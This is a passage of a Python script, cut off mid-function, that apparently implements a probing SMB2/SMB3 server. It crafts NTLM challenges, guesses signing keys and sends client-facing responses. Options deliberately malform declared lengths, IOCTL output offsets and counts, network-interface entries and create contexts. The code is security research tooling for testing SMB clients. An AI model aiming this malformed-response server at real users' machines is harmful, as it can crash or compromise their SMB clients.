#!/usr/bin/env python3
import argparse
import binascii
import hashlib
import hmac
import os
import socket
import struct
import threading
import time

from Crypto.Cipher import ARC4
from Crypto.Hash import CMAC, MD4
from Crypto.Cipher import AES


SMB2_FLAGS_SERVER_TO_REDIR = 0x00000001
SMB2_FLAGS_RELATED_OPERATIONS = 0x00000004
SMB2_FLAGS_SIGNED = 0x00000008
SMB2_CREDIT_RESPONSE = 1
SMB2_NEGOTIATE = 0
SMB2_SESSION_SETUP = 1
SMB2_LOGOFF = 2
SMB2_TREE_CONNECT = 3
SMB2_TREE_DISCONNECT = 4
SMB2_CREATE = 5
SMB2_CLOSE = 6
SMB2_IOCTL = 11
SMB2_ECHO = 13
SMB2_QUERY_DIRECTORY = 14
SMB2_CHANGE_NOTIFY = 15
SMB2_QUERY_INFO = 16
SMB2_SET_INFO = 17
SMB2_GLOBAL_CAP_DFS = 0x00000001
SMB2_GLOBAL_CAP_LEASING = 0x00000002
SMB2_GLOBAL_CAP_LARGE_MTU = 0x00000004
SMB2_GLOBAL_CAP_ENCRYPTION = 0x00000040
SMB2_PREAUTH_INTEGRITY_CAPABILITIES = 0x0001
SMB2_ENCRYPTION_CAPABILITIES = 0x0002
SMB2_SIGNING_CAPABILITIES = 0x0008
SMB2_PREAUTH_INTEGRITY_SHA512 = 0x0001
SMB2_ENCRYPTION_AES128_CCM = 0x0001
SMB2_ENCRYPTION_AES128_GCM = 0x0002
SMB2_ENCRYPTION_AES256_CCM = 0x0003
SMB2_ENCRYPTION_AES256_GCM = 0x0004
SMB2_SIGNING_AES128_CMAC = 0x0001
SMB2_SIGNING_AES128_GMAC = 0x0002
STATUS_SUCCESS = 0x00000000
STATUS_MORE_PROCESSING_REQUIRED = 0xC0000016
STATUS_LOGON_FAILURE = 0xC000006D
STATUS_NOT_SUPPORTED = 0xC00000BB
STATUS_INVALID_PARAMETER = 0xC000000D
STATUS_NO_SUCH_FILE = 0xC000000F
STATUS_NO_MORE_FILES = 0x80000006
FSCTL_QUERY_NETWORK_INTERFACE_INFO = 0x001401FC
FSCTL_SRV_REQUEST_RESUME_KEY = 0x00140078
FSCTL_VALIDATE_NEGOTIATE_INFO = 0x00140204

SPNEGO_NTLM = bytes.fromhex(
    "601c"
    "06062b0601050502"
    "a0123010a00e300c"
    "060a2b06010401823702020a"
)

SPNEGO_KRB5_NTLM = bytes.fromhex(
    "6027"
    "06062b0601050502"
    "a01d301ba0193017"
    "06092a864886f712010202"
    "060a2b06010401823702020a"
)


def nt_time_now():
    return int((time.time() + 11644473600) * 10_000_000)


def der_len(size):
    if size < 0x80:
        return bytes([size])
    raw = size.to_bytes((size.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(raw)]) + raw


def der_tlv(tag, data):
    return bytes([tag]) + der_len(len(data)) + data


def av_pair(avid, value):
    return struct.pack("<HH", avid, len(value)) + value


def ntlm_target_info(mode="basic", av_target_name=""):
    target_name = "SKYNECP".encode("utf-16le")
    target_info = av_pair(2, target_name) + av_pair(1, target_name)
    if mode == "rich":
        target_info += av_pair(7, struct.pack("<Q", nt_time_now()))
        target_info += av_pair(6, struct.pack("<I", 0x2))
        if av_target_name:
            target_info += av_pair(9, av_target_name.encode("utf-16le"))
        target_info += av_pair(10, b"\x00" * 16)
    target_info += struct.pack("<HH", 0, 0)
    return target_name, target_info


def ntlm_challenge(flags=0x628A8215, target_info_mode="basic", av_target_name=""):
    target_name, target_info = ntlm_target_info(target_info_mode, av_target_name)
    payload_off = 56
    return (
        b"NTLMSSP\x00"
        + struct.pack("<I", 2)
        + struct.pack("<HHI", len(target_name), len(target_name), payload_off)
        + struct.pack("<I", flags)
        + b"SKYNECP123"
        + (b"\x00" * 8)
        + struct.pack("<HHI", len(target_info), len(target_info), payload_off + len(target_name))
        + bytes.fromhex("0601b01d0000000f")
        + target_name
        + target_info
    )


def spnego_ntlm_challenge(flags=0x628A8215, neg_state_value=1, target_info_mode="basic", av_target_name=""):
    neg_state = der_tlv(0xA0, der_tlv(0x0A, bytes([neg_state_value & 0xFF])))
    supported_mech = der_tlv(0xA1, der_tlv(0x06, bytes.fromhex("2b06010401823702020a")))
    response_token = der_tlv(
        0xA2,
        der_tlv(0x04, ntlm_challenge(flags, target_info_mode, av_target_name)),
    )
    return der_tlv(0xA1, der_tlv(0x30, neg_state + supported_mech + response_token))


def spnego_complete():
    neg_state = der_tlv(0xA0, der_tlv(0x0A, b"\x00"))
    return der_tlv(0xA1, der_tlv(0x30, neg_state))


def nbt_pack(payload):
    if len(payload) > 0xFFFFFF:
        raise ValueError("payload too large")
    return bytes([0, (len(payload) >> 16) & 0xFF, (len(payload) >> 8) & 0xFF, len(payload) & 0xFF]) + payload


def recv_exact(conn, size):
    data = b""
    while len(data) < size:
        chunk = conn.recv(size - len(data))
        if not chunk:
            raise EOFError("connection closed")
        data += chunk
    return data


def recv_nbt(conn):
    hdr = recv_exact(conn, 4)
    size = (hdr[1] << 16) | (hdr[2] << 8) | hdr[3]
    return recv_exact(conn, size)


def send_nbt(conn, payload, post_tail=b""):
    conn.sendall(nbt_pack(payload) + post_tail)


def align8(value):
    return (value + 7) & ~7


def chain_smb2_responses(responses):
    out = []
    for idx, response in enumerate(responses):
        buf = bytearray(response)
        if idx > 0:
            flags = struct.unpack_from("<I", buf, 16)[0]
            struct.pack_into("<I", buf, 16, flags | SMB2_FLAGS_RELATED_OPERATIONS)
        if idx + 1 < len(responses):
            next_command = align8(len(buf))
            struct.pack_into("<I", buf, 20, next_command)
            out.append(bytes(buf))
            out.append(b"\x00" * (next_command - len(buf)))
        else:
            struct.pack_into("<I", buf, 20, 0)
            out.append(bytes(buf))
    return b"".join(out)


def _kdf_cmac(key, msg, out_bits=128):
    cmac = CMAC.new(key, ciphermod=AES)
    cmac.update(msg)
    return cmac.digest()[: out_bits // 8]


def kdf_counter_mode(key, label, context, out_bits=128, alg="cmac"):
    msg = struct.pack(">I", 1) + label + b"\x00" + context + struct.pack(">I", out_bits)
    if alg == "hmac-sha256":
        return hmac.new(key, msg, hashlib.sha256).digest()[: out_bits // 8]
    return _kdf_cmac(key, msg, out_bits)


def kdf_counter_mode_raw(key, label, context, out_bits=128, alg="cmac"):
    msg = struct.pack(">I", 1) + label + context + struct.pack(">I", out_bits)
    if alg == "hmac-sha256":
        return hmac.new(key, msg, hashlib.sha256).digest()[: out_bits // 8]
    return _kdf_cmac(key, msg, out_bits)


def smb311_preauth_update(current, message):
    return hashlib.sha512(current + message).digest()


def smb311_signing_key_candidates(session_keys, preauth_hash):
    candidates = []
    for key_name, session_key in session_keys.items():
        if not session_key:
            continue
        candidates.append(
            (
                f"{key_name}:311-preauth-sign:hmac-kdf",
                kdf_counter_mode(
                    session_key,
                    b"SMBSigningKey\x00",
                    preauth_hash,
                    alg="hmac-sha256",
                ),
                "cmac",
            )
        )
        candidates.append((f"{key_name}:311-direct-cmac", session_key, "cmac"))
    return candidates


def smb3_signing_key_candidates(session_keys, dialect):
    if dialect == 0x0311:
        return []
    if dialect not in (0x0300, 0x0302):
        return []
    candidates = []
    for key_name, session_key in session_keys.items():
        if not session_key:
            continue
        kdf_shapes = [
            ("kdf", b"SMB2AESCMAC", b"SmbSign"),
            ("kdf-reversed", b"SmbSign", b"SMB2AESCMAC"),
            ("kdf-label-nul", b"SMB2AESCMAC\x00", b"SmbSign"),
            ("kdf-context-nul", b"SMB2AESCMAC", b"SmbSign\x00"),
            ("kdf-both-nul", b"SMB2AESCMAC\x00", b"SmbSign\x00"),
            ("kdf-smbsigncase", b"SMB2AESCMAC", b"SMBSign"),
            ("kdf-311-sign", b"SMBSigningKey", b"SmbSign"),
            ("kdf-311-cipher", b"SMBC2SCipherKey", b"SmbSign"),
        ]
        for shape_name, label, context in kdf_shapes:
            candidates.append(
                (
                    f"{key_name}:{shape_name}:cmac-kdf",
                    kdf_counter_mode(session_key, label, context),
                    "cmac",
                )
            )
            candidates.append(
                (
                    f"{key_name}:{shape_name}:hmac-kdf",
                    kdf_counter_mode(session_key, label, context, alg="hmac-sha256"),
                    "cmac",
                )
            )
        candidates.extend(
            [
                (
                    f"{key_name}:kdf-nullctx:cmac-kdf",
                    kdf_counter_mode_raw(session_key, b"SMB2AESCMAC\x00", b"SmbSign\x00"),
                    "cmac",
                ),
                (
                    f"{key_name}:kdf-nullctx:hmac-kdf",
                    kdf_counter_mode_raw(
                        session_key, b"SMB2AESCMAC\x00", b"SmbSign\x00", alg="hmac-sha256"
                    ),
                    "cmac",
                ),
                (f"{key_name}:direct-cmac", session_key, "cmac"),
                (f"{key_name}:direct-hmac", session_key, "hmac-sha256"),
            ]
        )
    return candidates


def select_signing_key(candidates, filter_text):
    if not candidates:
        return None
    if not filter_text:
        return candidates[0]
    for name, key, alg in candidates:
        if filter_text in f"{name}:{alg}":
            return name, key, alg
    return None


def smb2_signature(payload, key, alg):
    if alg == "cmac":
        cmac = CMAC.new(key, ciphermod=AES)
        cmac.update(payload)
        return cmac.digest()
    if alg == "hmac-sha256":
        return hmac.new(key, payload, hashlib.sha256).digest()[:16]
    raise ValueError(f"unknown SMB signing algorithm {alg!r}")


def sign_smb3_response(payload, signing_key, signing_alg):
    if not signing_key or len(payload) < 64 or not payload.startswith(b"\xfeSMB"):
        return payload
    buf = bytearray(payload)
    flags = struct.unpack_from("<I", buf, 16)[0]
    struct.pack_into("<I", buf, 16, flags | SMB2_FLAGS_SIGNED)
    buf[48:64] = b"\x00" * 16
    buf[48:64] = smb2_signature(bytes(buf), signing_key, signing_alg)
    return bytes(buf)


def verify_smb3_signature(payload, signing_key, signing_alg):
    if not signing_key or len(payload) < 64 or not payload.startswith(b"\xfeSMB"):
        return None
    hdr = parse_smb2_header(payload)
    if not hdr or not (hdr["flags"] & SMB2_FLAGS_SIGNED):
        return None
    expected = payload[48:64]
    buf = bytearray(payload)
    buf[48:64] = b"\x00" * 16
    actual = smb2_signature(bytes(buf), signing_key, signing_alg)
    return actual == expected, expected.hex(), actual.hex()


def verify_smb3_signature_modes(payload, signing_key, signing_alg):
    if not signing_key or len(payload) < 64 or not payload.startswith(b"\xfeSMB"):
        return []
    hdr = parse_smb2_header(payload)
    if not hdr or not (hdr["flags"] & SMB2_FLAGS_SIGNED):
        return []
    expected = payload[48:64]
    checks = []

    normal = bytearray(payload)
    normal[48:64] = b"\x00" * 16
    checks.append(("normal", smb2_signature(bytes(normal), signing_key, signing_alg)))

    clear_signed = bytearray(normal)
    flags = struct.unpack_from("<I", clear_signed, 16)[0]
    struct.pack_into("<I", clear_signed, 16, flags & ~SMB2_FLAGS_SIGNED)
    checks.append(("clear-signed-flag", smb2_signature(bytes(clear_signed), signing_key, signing_alg)))

    nbt_prefixed = struct.pack(">I", len(normal))[1:] + bytes(normal)
    checks.append(("nbt3-prefixed", smb2_signature(nbt_prefixed, signing_key, signing_alg)))

    nbss_prefixed = struct.pack(">I", len(normal)) + bytes(normal)
    checks.append(("nbss4-prefixed", smb2_signature(nbss_prefixed, signing_key, signing_alg)))

    return [(name, actual == expected, expected.hex(), actual.hex()) for name, actual in checks]


def smb2_header(command, message_id, status=0, session_id=0, tree_id=0, next_command=0):
    return struct.pack(
        "<4sHHIHHIIQI I Q16s".replace(" ", ""),
        b"\xfeSMB",
        64,
        0,
        status,
        command,
        SMB2_CREDIT_RESPONSE,
        SMB2_FLAGS_SERVER_TO_REDIR,
        next_command,
        message_id,
        0,
        tree_id,
        session_id,
        b"\x00" * 16,
    )


def filetime_now():
    return int((time.time() + 11644473600) * 10_000_000)


def negotiate_context(context_type, data):
    ctx = struct.pack("<HHI", context_type, len(data), 0) + data
    return ctx + (b"\x00" * (align8(len(ctx)) - len(ctx)))


def default_negotiate_contexts():
    salt = b"skynecp-preauth-salt-for-smb3.1.1"[:32].ljust(32, b"\x00")
    preauth = struct.pack(
        "<HHH",
        1,
        len(salt),
        SMB2_PREAUTH_INTEGRITY_SHA512,
    ) + salt
    encryption = struct.pack(
        "<HH",
        1,
        SMB2_ENCRYPTION_AES128_GCM,
    )
    signing = struct.pack(
        "<HH",
        1,
        SMB2_SIGNING_AES128_CMAC,
    )
    contexts = [
        negotiate_context(SMB2_PREAUTH_INTEGRITY_CAPABILITIES, preauth),
        negotiate_context(SMB2_ENCRYPTION_CAPABILITIES, encryption),
        negotiate_context(SMB2_SIGNING_CAPABILITIES, signing),
    ]
    return b"".join(contexts), len(contexts)


def negotiate_response(message_id, dialect, security_mode, blob, capabilities, include_contexts=True):
    contexts = b""
    context_count = 0
    context_offset = 0
    if include_contexts and dialect == 0x0311:
        blob_pad = b"\x00" * (align8(64 + 64 + len(blob)) - (64 + 64 + len(blob)))
        contexts, context_count = default_negotiate_contexts()
        context_offset = 64 + 64 + len(blob) + len(blob_pad)
    else:
        blob_pad = b""

    fixed = struct.pack(
        "<HHHH16sIIIIQQHHI",
        65,
        security_mode,
        dialect,
        context_count,
        b"SKYNECPSMBPROBE!!!"[:16],
        capabilities,
        0x100000,
        0x100000,
        0x100000,
        filetime_now(),
        filetime_now(),
        64 + 64,
        len(blob),
        context_offset,
    )
    return smb2_header(SMB2_NEGOTIATE, message_id) + fixed + blob + blob_pad + contexts


def session_setup_response(
    message_id,
    session_id,
    status,
    blob,
    flags=0,
    struct_size=9,
    declared_blob_len=None,
    trailer=b"",
):
    sec_len = len(blob) if declared_blob_len is None else declared_blob_len
    fixed = struct.pack("<HHHH", struct_size, flags, 64 + 8, sec_len)
    return smb2_header(SMB2_SESSION_SETUP, message_id, status=status, session_id=session_id) + fixed + blob + trailer


def tree_connect_response(message_id, session_id, tree_id):
    fixed = struct.pack(
        "<HBBIII",
        16,
        1,
        0,
        0,
        0,
        0x001F01FF,
    )
    return smb2_header(SMB2_TREE_CONNECT, message_id, session_id=session_id, tree_id=tree_id) + fixed


def create_context_response(name, data):
    name = name.encode("ascii")
    if len(name) != 4:
        raise ValueError("SMB2 create context names must be 4 bytes")
    item = struct.pack("<IHHHHI", 0, 16, 4, 0, 24, len(data)) + name + (b"\x00" * 4) + data
    return item + (b"\x00" * (align8(len(item)) - len(item)))


def chain_create_contexts(contexts):
    out = []
    for idx, context in enumerate(contexts):
        buf = bytearray(context)
        if idx + 1 < len(contexts):
            struct.pack_into("<I", buf, 0, len(buf))
        out.append(bytes(buf))
    return b"".join(out)


def requested_create_context_response(
    contexts,
    bad_mxac=False,
    aapl_reply_bitmap=3,
    aapl_server_caps=0x7,
    aapl_volume_caps=0x3F,
):
    responses = []
    names = {ctx["name"] for ctx in contexts}
    if "AAPL" in names:
        # kAAPL_SERVER_QUERY response: cmd=1, pad=0, reply bitmap=server+volume caps.
        responses.append(
            create_context_response(
                "AAPL",
                struct.pack("<IIQQQ", 1, 0, aapl_reply_bitmap, aapl_server_caps, aapl_volume_caps),
            )
        )
    if "MxAc" in names:
        data = struct.pack("<I", 0) if bad_mxac else struct.pack("<II", 0, 0x001F01FF)
        responses.append(create_context_response("MxAc", data))
    return chain_create_contexts(responses)


def create_response(
    message_id,
    session_id,
    tree_id,
    file_id,
    contexts=None,
    bad_mxac=False,
    aapl_reply_bitmap=3,
    aapl_server_caps=0x7,
    aapl_volume_caps=0x3F,
    file_size=0,
    file_attrs=0x10,
):
    now = filetime_now()
    create_contexts = requested_create_context_response(
        contexts or [],
        bad_mxac=bad_mxac,
        aapl_reply_bitmap=aapl_reply_bitmap,
        aapl_server_caps=aapl_server_caps,
        aapl_volume_caps=aapl_volume_caps,
    )
    create_context_offset = 64 + 88 if create_contexts else 0
    fixed = struct.pack(
        "<HBBIQQQQQQII16sII",
        89,
        0,
        0,
        1,
        now,
        now,
        now,
        now,
        file_size,
        file_size,
        file_attrs,
        0,
        file_id,
        create_context_offset,
        len(create_contexts),
    )
    return smb2_header(SMB2_CREATE, message_id, session_id=session_id, tree_id=tree_id) + fixed + create_contexts


def logoff_response(message_id, session_id):
    return smb2_header(SMB2_LOGOFF, message_id, session_id=session_id) + struct.pack("<HH", 4, 0)


def tree_disconnect_response(message_id, session_id, tree_id):
    return smb2_header(SMB2_TREE_DISCONNECT, message_id, session_id=session_id, tree_id=tree_id) + struct.pack("<HH", 4, 0)


def close_response(message_id, session_id, tree_id):
    now = filetime_now()
    fixed = struct.pack(
        "<HHIQQQQQQI",
        60,
        0,
        0,
        now,
        now,
        now,
        now,
        0,
        0,
        0x10,
    )
    return smb2_header(SMB2_CLOSE, message_id, session_id=session_id, tree_id=tree_id) + fixed


def set_info_response(message_id, session_id, tree_id):
    return smb2_header(SMB2_SET_INFO, message_id, session_id=session_id, tree_id=tree_id) + struct.pack("<HH", 2, 0)


def fs_info_payload(info_class):
    name = "SKYNECPFS".encode("utf-16le")
    label = "SKYNECP".encode("utf-16le")
    if info_class == 1:
        return struct.pack("<QII?", filetime_now(), 0x4F524E49, len(label), False) + label
    if info_class == 3:
        return struct.pack("<QQII", 0x100000, 0x80000, 8, 512)
    if info_class == 5:
        return struct.pack("<III", 0x00000003, 255, len(name)) + name
    if info_class == 7:
        return struct.pack("<QQQII", 0x100000, 0x80000, 0x80000, 8, 512)
    if info_class == 11:
        return b"\x00" * 64
    return struct.pack("<QQII", 0x100000, 0x80000, 8, 512)


def file_info_payload(info_class, file_size=0, file_attrs=0x10):
    now = filetime_now()
    is_dir = 1 if (file_attrs & 0x10) else 0
    if info_class == 4:
        return struct.pack("<QQQQII", now, now, now, now, file_attrs, 0)
    if info_class == 5:
        return struct.pack("<QQIBBxx", file_size, file_size, 1, 0, is_dir)
    if info_class == 18:
        return (
            file_info_payload(4, file_size=file_size, file_attrs=file_attrs)
            + file_info_payload(5, file_size=file_size, file_attrs=file_attrs)
            + struct.pack("<Q", 1)
            + struct.pack("<I", 0)
            + struct.pack("<I", 0x001F01FF)
            + struct.pack("<Q", 0)
            + struct.pack("<I", 0)
            + struct.pack("<I", 0)
            + struct.pack("<I", 0)
        )
    if info_class == 34:
        return struct.pack("<QQQQQQI", now, now, now, now, file_size, file_size, file_attrs)
    return file_info_payload(5, file_size=file_size, file_attrs=file_attrs)


def query_info_response(
    message_id,
    session_id,
    tree_id,
    info_type,
    info_class,
    struct_size=9,
    declared_len=None,
    file_size=0,
    file_attrs=0x10,
):
    if info_type == 2:
        data = fs_info_payload(info_class)
    else:
        data = file_info_payload(info_class, file_size=file_size, file_attrs=file_attrs)
    fixed = struct.pack("<HHI", struct_size, 64 + 8, len(data) if declared_len is None else declared_len)
    return smb2_header(SMB2_QUERY_INFO, message_id, session_id=session_id, tree_id=tree_id) + fixed + data


def network_interface_payload(
    port,
    count=1,
    dup_addr=True,
    inc_ip=False,
    next_offset=152,
    last_next_offset=0,
    pokes=None,
):
    entries = []
    count = max(1, min(count, 1024))
    next_offset &= 0xFFFFFFFF
    last_next_offset &= 0xFFFFFFFF
    for i in range(count):
        last = i == count - 1
        ip_last = 1
        if inc_ip or not dup_addr:
            ip_last = ((ip_last - 1 + i) % 254) + 1
        sockaddr = (
            struct.pack("<H", 2)
            + struct.pack("!H", port & 0xFFFF)
            + bytes([192, 168, 64, ip_last])
            + (b"\x00" * 8)
        )
        sockaddr = sockaddr + (b"\x00" * (128 - len(sockaddr)))
        entries.append(
            struct.pack(
                "<IIIIQ",
                last_next_offset if last else next_offset,
                i + 1,
                1,
                0,
                10_000_000_000,
            )
            + sockaddr
        )
    payload = bytearray(b"".join(entries))
    for offset, data in pokes or ():
        end = offset + len(data)
        if offset < 0 or end > len(payload):
            raise ValueError(f"server interface poke out of range: {offset}:{data.hex()}")
        payload[offset:end] = data
    return bytes(payload)


def parse_payload_pokes(spec):
    pokes = []
    if not spec:
        return pokes
    for item in spec.split(","):
        item = item.strip()
        if not item:
            continue
        off_s, hex_s = item.split(":", 1)
        hex_s = hex_s.replace(" ", "").replace("_", "")
        pokes.append((int(off_s, 0), binascii.unhexlify(hex_s)))
    return pokes


def parse_ioctl_data_map(spec):
    mapping = {}

    if not spec:
        return mapping
    for item in spec.split(","):
        item = item.strip()
        if not item:
            continue
        if "=" not in item:
            raise ValueError(f"invalid --ioctl-data-map item '{item}' (expected CODE=BLOB)")
        code_s, blob_s = item.split("=", 1)
        mapping[int(code_s.strip(), 0)] = blob_from_arg(blob_s.strip())
    return mapping


def parse_u32_map(spec, name):
    mapping = {}
    if not spec:
        return mapping
    for item in spec.split(","):
        item = item.strip()
        if not item:
            continue
        if "=" not in item:
            raise ValueError(f"invalid --{name} item '{item}' (expected KEY=VALUE)")
        key_s, value_s = item.split("=", 1)
        mapping[int(key_s.strip(), 0) & 0xFFFFFFFF] = int(value_s.strip(), 0) & 0xFFFFFFFF
    return mapping


def parse_u32_seq_map(spec, name):
    mapping = {}
    if not spec:
        return mapping
    for item in spec.split(","):
        item = item.strip()
        if not item:
            continue
        if "=" not in item:
            raise ValueError(f"invalid --{name} item '{item}' (expected KEY=VALUE|VALUE)")
        key_s, values_s = item.split("=", 1)
        values = [
            int(value.strip(), 0) & 0xFFFFFFFF
            for value in values_s.split("|")
            if value.strip()
        ]
        if not values:
            raise ValueError(f"invalid --{name} item '{item}' (empty value sequence)")
        mapping[int(key_s.strip(), 0) & 0xFFFFFFFF] = values
    return mapping


def seq_value(mapping, key, index, fallback):
    values = mapping.get(key)
    if not values:
        return fallback
    return values[min(index, len(values) - 1)]


def send_udp_trigger(host, port, payload, label):
    if port <= 0:
        return
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
            sock.sendto(payload, (host, port))
        print(
            f"[*] sent udp trigger {label} to {host}:{port} len={len(payload)}",
            flush=True,
        )
    except OSError as exc:
        print(
            f"[!] udp trigger {label} to {host}:{port} failed: {exc}",
            flush=True,
        )


def parse_float_seq_map(spec, name):
    mapping = {}
    if not spec:
        return mapping
    for item in spec.split(","):
        item = item.strip()
        if not item:
            continue
        if "=" not in item:
            raise ValueError(f"invalid --{name} item '{item}' (expected KEY=VALUE|VALUE)")
        key_s, values_s = item.split("=", 1)
        values = [
            float(value.strip())
            for value in values_s.split("|")
            if value.strip()
        ]
        if not values:
            raise ValueError(f"invalid --{name} item '{item}' (empty value sequence)")
        mapping[int(key_s.strip(), 0) & 0xFFFFFFFF] = values
    return mapping


def parse_blob_map(spec, name):
    mapping = {}
    if not spec:
        return mapping
    for item in spec.split(","):
        item = item.strip()
        if not item:
            continue
        if "=" not in item:
            raise ValueError(f"invalid --{name} item '{item}' (expected KEY=VALUE)")
        key_s, value_s = item.split("=", 1)
        mapping[int(key_s.strip(), 0) & 0xFFFFFFFF] = blob_from_arg(value_s.strip())
    return mapping


def parse_blob_seq_map(spec, name):
    mapping = {}
    if not spec:
        return mapping
    for item in spec.split(","):
        item = item.strip()
        if not item:
            continue
        if "=" not in item:
            raise ValueError(f"invalid --{name} item '{item}' (expected KEY=VALUE|VALUE)")
        key_s, values_s = item.split("=", 1)
        values = [
            blob_from_arg(value.strip())
            for value in values_s.split("|")
            if value.strip()
        ]
        if not values:
            raise ValueError(f"invalid --{name} item '{item}' (empty value sequence)")
        mapping[int(key_s.strip(), 0) & 0xFFFFFFFF] = values
    return mapping


def validate_negotiate_payload(dialect, security_mode, capabilities):
    return (
        struct.pack("<I", capabilities)
        + b"SKYNECPSMBPROBE!!!"[:16]
        + struct.pack("<HH", security_mode, dialect)
    )


def ioctl_response(
    message_id,
    session_id,
    tree_id,
    ctl_code,
    file_id,
    dialect,
    security_mode,
    capabilities,
    port=445,
    interface_count=1,
    interface_dup_addr=True,
    interface_inc_ip=False,
    interface_next_offset=152,
    interface_last_next_offset=0,
    interface_pokes=None,
    generic_ioctl_codes=None,
    generic_ioctl_data=b"",
    ioctl_data_map=None,
    ioctl_data_override=None,
    ioctl_response_ctl_code=None,
    ioctl_output_offset=None,
    ioctl_output_offset_map=None,
    ioctl_output_count=None,
    ioctl_output_count_map=None,
    ioctl_output_count_override=None,
    ioctl_output_pad_byte=0,
    ioctl_output_pad_prefix_map=None,
    status=STATUS_SUCCESS,
):
    data, output_offset, output_count, pad = resolve_ioctl_response_layout(
        ctl_code,
        dialect,
        security_mode,
        capabilities,
        port=port,
        interface_count=interface_count,
        interface_dup_addr=interface_dup_addr,
        interface_inc_ip=interface_inc_ip,
        interface_next_offset=interface_next_offset,
        interface_last_next_offset=interface_last_next_offset,
        interface_pokes=interface_pokes,
        generic_ioctl_codes=generic_ioctl_codes,
        generic_ioctl_data=generic_ioctl_data,
        ioctl_data_map=ioctl_data_map,
        ioctl_data_override=ioctl_data_override,
        ioctl_output_offset=ioctl_output_offset,
        ioctl_output_offset_map=ioctl_output_offset_map,
        ioctl_output_count=ioctl_output_count,
        ioctl_output_count_map=ioctl_output_count_map,
        ioctl_output_count_override=ioctl_output_count_override,
        ioctl_output_pad_byte=ioctl_output_pad_byte,
        ioctl_output_pad_prefix_map=ioctl_output_pad_prefix_map,
    )
    ctl_key = ctl_code & 0xFFFFFFFF
    fixed = struct.pack(
        "<HHI16sIIIIII",
        49,
        0,
        (ctl_key if ioctl_response_ctl_code is None else ioctl_response_ctl_code) & 0xFFFFFFFF,
        file_id,
        0,
        0,
        output_offset,
        output_count,
        0,
        0,
    )
    return (
        smb2_header(SMB2_IOCTL, message_id, status=status, session_id=session_id, tree_id=tree_id)
        + fixed
        + pad
        + data
    )


def resolve_ioctl_response_layout(
    ctl_code,
    dialect,
    security_mode,
    capabilities,
    port=445,
    interface_count=1,
    interface_dup_addr=True,
    interface_inc_ip=False,
    interface_next_offset=152,
    interface_last_next_offset=0,
    interface_pokes=None,
    generic_ioctl_codes=None,
    generic_ioctl_data=b"",
    ioctl_data_map=None,
    ioctl_data_override=None,
    ioctl_output_offset=None,
    ioctl_output_offset_map=None,
    ioctl_output_count=None,
    ioctl_output_count_map=None,
    ioctl_output_count_override=None,
    ioctl_output_pad_byte=0,
    ioctl_output_pad_prefix_map=None,
):
    generic_ioctl_codes = generic_ioctl_codes or set()
    ioctl_data_map = ioctl_data_map or {}
    ioctl_output_offset_map = ioctl_output_offset_map or {}
    ioctl_output_count_map = ioctl_output_count_map or {}
    ioctl_output_pad_prefix_map = ioctl_output_pad_prefix_map or {}

    ctl_key = ctl_code & 0xFFFFFFFF
    if ioctl_data_override is not None:
        data = ioctl_data_override
    elif ctl_code in ioctl_data_map:
        data = ioctl_data_map[ctl_code]
    elif ctl_code == FSCTL_QUERY_NETWORK_INTERFACE_INFO:
        data = network_interface_payload(
            port,
            count=interface_count,
            dup_addr=interface_dup_addr,
            inc_ip=interface_inc_ip,
            next_offset=interface_next_offset,
            last_next_offset=interface_last_next_offset,
            pokes=interface_pokes,
        )
    elif ctl_code == FSCTL_SRV_REQUEST_RESUME_KEY:
        data = b"SKYNECP-RESUME-KEY".ljust(32, b"\x00")
    elif ctl_code == FSCTL_VALIDATE_NEGOTIATE_INFO:
        data = validate_negotiate_payload(dialect, security_mode, capabilities)
    elif ctl_code in generic_ioctl_codes:
        data = generic_ioctl_data
    else:
        data = b""

    output_offset_override = ioctl_output_offset_map.get(ctl_key, ioctl_output_offset)
    if output_offset_override is None:
        output_offset = 64 + 48 if data else 0
    else:
        output_offset = output_offset_override & 0xFFFFFFFF

    if ioctl_output_count_override is None:
        output_count_override = ioctl_output_count_map.get(ctl_key, ioctl_output_count)
    else:
        output_count_override = ioctl_output_count_override
    output_count = len(data) if output_count_override is None else output_count_override & 0xFFFFFFFF

    pad = b""
    if data and output_offset > 64 + 48:
        pad_len = output_offset - (64 + 48)
        pad_prefix = ioctl_output_pad_prefix_map.get(ctl_key, b"")
        if len(pad_prefix) > pad_len:
            pad_prefix = pad_prefix[:pad_len]
        pad = pad_prefix + (bytes([ioctl_output_pad_byte & 0xFF]) * (pad_len - len(pad_prefix)))

    return data, output_offset, output_count, pad


def echo_response(message_id, session_id):
    return smb2_header(SMB2_ECHO, message_id, session_id=session_id) + struct.pack("<HH", 4, 0)


def change_notify_response(message_id, session_id, tree_id):
    fixed = struct.pack("<HHI", 9, 0, 0)
    return smb2_header(SMB2_CHANGE_NOTIFY, message_id, session_id=session_id, tree_id=tree_id) + fixed


def query_directory_entry(
    name=".",
    next_entry_offset=0,
    file_name_len=None,
    actual_len=0,
    pad_to_next=False,
    file_size=0,
    file_attrs=0x10,
    file_id=1,
):
    now = filetime_now()
    name_bytes = name.encode("utf-16le")
    entry = (
        struct.pack(
            "<IIQQQQQQII",
            next_entry_offset,
            1,
            now,
            now,
            now,
            now,
            file_size,
            file_size,
            file_attrs,
            len(name_bytes) if file_name_len is None else file_name_len,
        )
        + struct.pack("<I", 0)
        + (b"\x00" * 28)
        + struct.pack("<Q", file_id)
        + name_bytes
    )
    target_len = actual_len
    if pad_to_next and next_entry_offset:
        target_len = max(target_len, next_entry_offset)
    if target_len:
        if len(entry) < target_len:
            entry += b"\x00" * (target_len - len(entry))
        else:
            entry = entry[:target_len]
    return entry


def query_directory_entries(
    entry_count=1,
    first_name=".",
    second_name="..",
    next_entry_offset=0,
    second_next_entry_offset=0,
    file_name_len=None,
    second_file_name_len=None,
    actual_len=0,
    second_actual_len=0,
    pad_to_next=False,
    align_first_to_next=True,
    file_size=0,
    file_attrs=0x10,
    file_id=1,
):
    if entry_count <= 1:
        return query_directory_entry(
            first_name,
            next_entry_offset=next_entry_offset,
            file_name_len=file_name_len,
            actual_len=actual_len,
            pad_to_next=pad_to_next,
            file_size=file_size,
            file_attrs=file_attrs,
            file_id=file_id,
        )

    first_next = next_entry_offset or 112
    first = query_directory_entry(
        first_name,
        next_entry_offset=first_next,
        file_name_len=file_name_len,
        actual_len=actual_len,
        pad_to_next=False,
        file_size=file_size,
        file_attrs=file_attrs,
        file_id=file_id,
    )
    if align_first_to_next:
        if len(first) < first_next:
            first += b"\x00" * (first_next - len(first))
        elif len(first) > first_next:
            first = first[:first_next]

    second = query_directory_entry(
        second_name,
